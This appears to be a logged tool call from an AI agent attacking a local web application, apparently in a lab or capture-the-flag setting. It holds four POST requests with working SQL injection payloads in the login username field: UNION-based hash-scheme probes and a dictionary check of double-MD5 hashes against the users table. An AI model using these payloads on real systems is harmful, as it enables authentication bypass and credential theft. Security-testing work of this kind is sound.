# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t_left_sha256","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT LEFT(SHA2('pass1234',256),32) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"假设 SHA256 前32位","tool_name":"do_http_request"},{"identifier":"t_md5_sha1","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT MD5(SHA1('pass1234')) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"假设 md5(sha1(p))","tool_name":"do_http_request"},{"identifier":"t_left_sha1","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT LEFT(SHA1('pass1234'),32) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"假设 SHA1 前32位","tool_name":"do_http_request"},{"identifier":"dict_double_md5","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT password FROM users LIMIT 1) IN (MD5(MD5('admin123')),MD5(MD5('password')),MD5(MD5('admin')),MD5(MD5('123456')),MD5(MD5('12345678')),MD5(MD5('pass1234')),MD5(MD5('password123')),MD5(MD5('Password123')),MD5(MD5('admin@123')),MD5(MD5('Admin@123')),MD5(MD5('qwerty')),MD5(MD5('abc123')),MD5(MD5('admin1234')),MD5(MD5('root')),MD5(MD5('toor')),MD5(MD5('letmein')),MD5(MD5('welcome')),MD5(MD5('secret')),MD5(MD5('payroll')),MD5(MD5('payroll123')),MD5(MD5('PayBuddies')),MD5(MD5('paybuddies')),MD5(MD5('employee')),MD5(MD5('staff')),MD5(MD5('hr123456')),MD5(MD5('hr@123')),MD5(MD5('admin888')),MD5(MD5('admin666')),MD5(MD5('P@ssw0rd')),MD5(MD5('Passw0rd')),MD5(MD5('qwerty123')),MD5(MD5('1qaz2wsx'))) -- -"},"max-body-size":256,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"双重 md5 字典集合匹配","tool_name":"do_http_request"}],"identifier":"test_double_hash_and_truncation"}
```

